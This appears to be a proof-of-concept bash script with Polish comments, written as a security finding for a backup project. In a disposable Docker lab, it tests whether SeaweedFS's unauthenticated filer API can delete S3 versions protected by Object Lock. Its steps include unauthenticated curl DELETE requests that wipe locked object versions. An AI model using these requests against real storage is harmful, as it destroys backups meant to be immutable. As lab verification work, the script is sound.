#!/usr/bin/env bash
# Ustalenie bezpieczeństwa z PoC-2 (zagrożenie T-03): czy API filera SeaweedFS omija Object Lock?
#
# SeaweedFS uruchomiony z domyślnym wiązaniem adresów (`weed server -s3`, jak w większości poradników)
# wystawia na adresie kontenera także filer (8888), master (9333) i volume (8080) — bez uwierzytelnienia.
# Skrypt: zakłada przez S3 bucket z Object Lock (GOVERNANCE, 1 dzień), zapisuje obiekt, sprawdza, że S3
# odmawia usunięcia wersji, a potem usuwa tę samą wersję przez HTTP filera, bez żadnych kluczy.
#
# Użycie (z katalogu głównego repozytorium):  bash poc/poc2-kopie-s3/eksperyment-filer.sh [plik_wyniku]
# Środowisko jest jednorazowe (sieć i kontener feniks-exp*), klucze losowe, usuwane na końcu.
set -uo pipefail

OUT=${1:-/dev/stdout}
WORK=$(mktemp -d)
NET=feniks-exp
KEY="EXP$(LC_ALL=C tr -dc 'A-Z0-9' </dev/urandom | head -c 17)"
SECRET="$(LC_ALL=C tr -dc 'A-Za-z0-9' </dev/urandom | head -c 40)"
printf '{"identities":[{"name":"admin","credentials":[{"accessKey":"%s","secretKey":"%s"}],"actions":["Admin","Read","Write","List","Tagging"]}]}\n' \
    "$KEY" "$SECRET" > "$WORK/s3.json"

aws_() {
    docker run --rm --network "$NET" -e AWS_ACCESS_KEY_ID="$KEY" -e AWS_SECRET_ACCESS_KEY="$SECRET" \
        -e AWS_DEFAULT_REGION=us-east-1 -e AWS_ENDPOINT_URL=http://feniks-exp-s3:8333 -e AWS_MAX_ATTEMPTS=1 \
        -v "$WORK":/w amazon/aws-cli:2.42.1 "$@"
}
curl_() { docker run --rm --network "$NET" --entrypoint curl amazon/aws-cli:2.42.1 -s -m 5 "$@"; }
cleanup() { docker rm -f feniks-exp-s3 >/dev/null 2>&1; docker network rm "$NET" >/dev/null 2>&1; rm -rf "$WORK"; }
trap cleanup EXIT

{
echo "# Eksperyment: API filera SeaweedFS a Object Lock — $(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "# obraz: chrislusf/seaweedfs:4.54, tryb: weed server -s3 (domyślne wiązanie adresów)"
docker network create "$NET" >/dev/null
docker run -d --name feniks-exp-s3 --label feniks.lab=true --network "$NET" -v "$WORK/s3.json":/cfg/s3.json:ro \
    --entrypoint /usr/bin/weed chrislusf/seaweedfs:4.54 server -dir=/data -s3 -s3.port=8333 \
    -s3.config=/cfg/s3.json -s3.port.iceberg=0 -s3.port.lance=0 >/dev/null
for _ in $(seq 1 30); do aws_ s3api list-buckets >/dev/null 2>&1 && break; sleep 1; done

echo; echo "== 1) S3: bucket z Object Lock (GOVERNANCE, 1 dzień) i obiekt"
aws_ s3api create-bucket --bucket kopie --object-lock-enabled-for-bucket --output text
aws_ s3api put-object-lock-configuration --bucket kopie --object-lock-configuration \
    '{"ObjectLockEnabled":"Enabled","Rule":{"DefaultRetention":{"Mode":"GOVERNANCE","Days":1}}}'
echo "kopia zapasowa" > "$WORK/kopia.txt"
V=$(aws_ s3api put-object --bucket kopie --key kopia.txt --body /w/kopia.txt --query VersionId --output text)
echo "wersja obiektu: $V"
aws_ s3api get-object-retention --bucket kopie --key kopia.txt --version-id "$V" --output json

echo; echo "== 2) S3: usunięcie zablokowanej wersji (oczekiwana odmowa)"
aws_ s3api delete-object --bucket kopie --key kopia.txt --version-id "$V" 2>&1 | tail -1

echo; echo "== 3) filer HTTP :8888, BEZ uwierzytelnienia: listing wersji obiektu"
curl_ -H 'Accept: application/json' "http://feniks-exp-s3:8888/buckets/kopie/kopia.txt.versions/" | head -c 300; echo " …"

echo; echo "== 4) filer HTTP :8888, BEZ uwierzytelnienia: DELETE"
curl_ -o /dev/null -w 'DELETE /buckets/kopie/kopia.txt.versions -> HTTP %{http_code}\n' -X DELETE \
    "http://feniks-exp-s3:8888/buckets/kopie/kopia.txt.versions?recursive=true"
curl_ -o /dev/null -w 'DELETE /buckets/kopie/kopia.txt -> HTTP %{http_code}\n' -X DELETE \
    "http://feniks-exp-s3:8888/buckets/kopie/kopia.txt?recursive=true"

echo; echo "== 5) S3 po ataku przez filer: lista wersji i odczyt zablokowanej wersji"
aws_ s3api list-object-versions --bucket kopie --output json 2>&1
aws_ s3api get-object --bucket kopie --key kopia.txt --version-id "$V" /w/odczyt.txt 2>&1 | tail -1
} > "$OUT" 2>&1
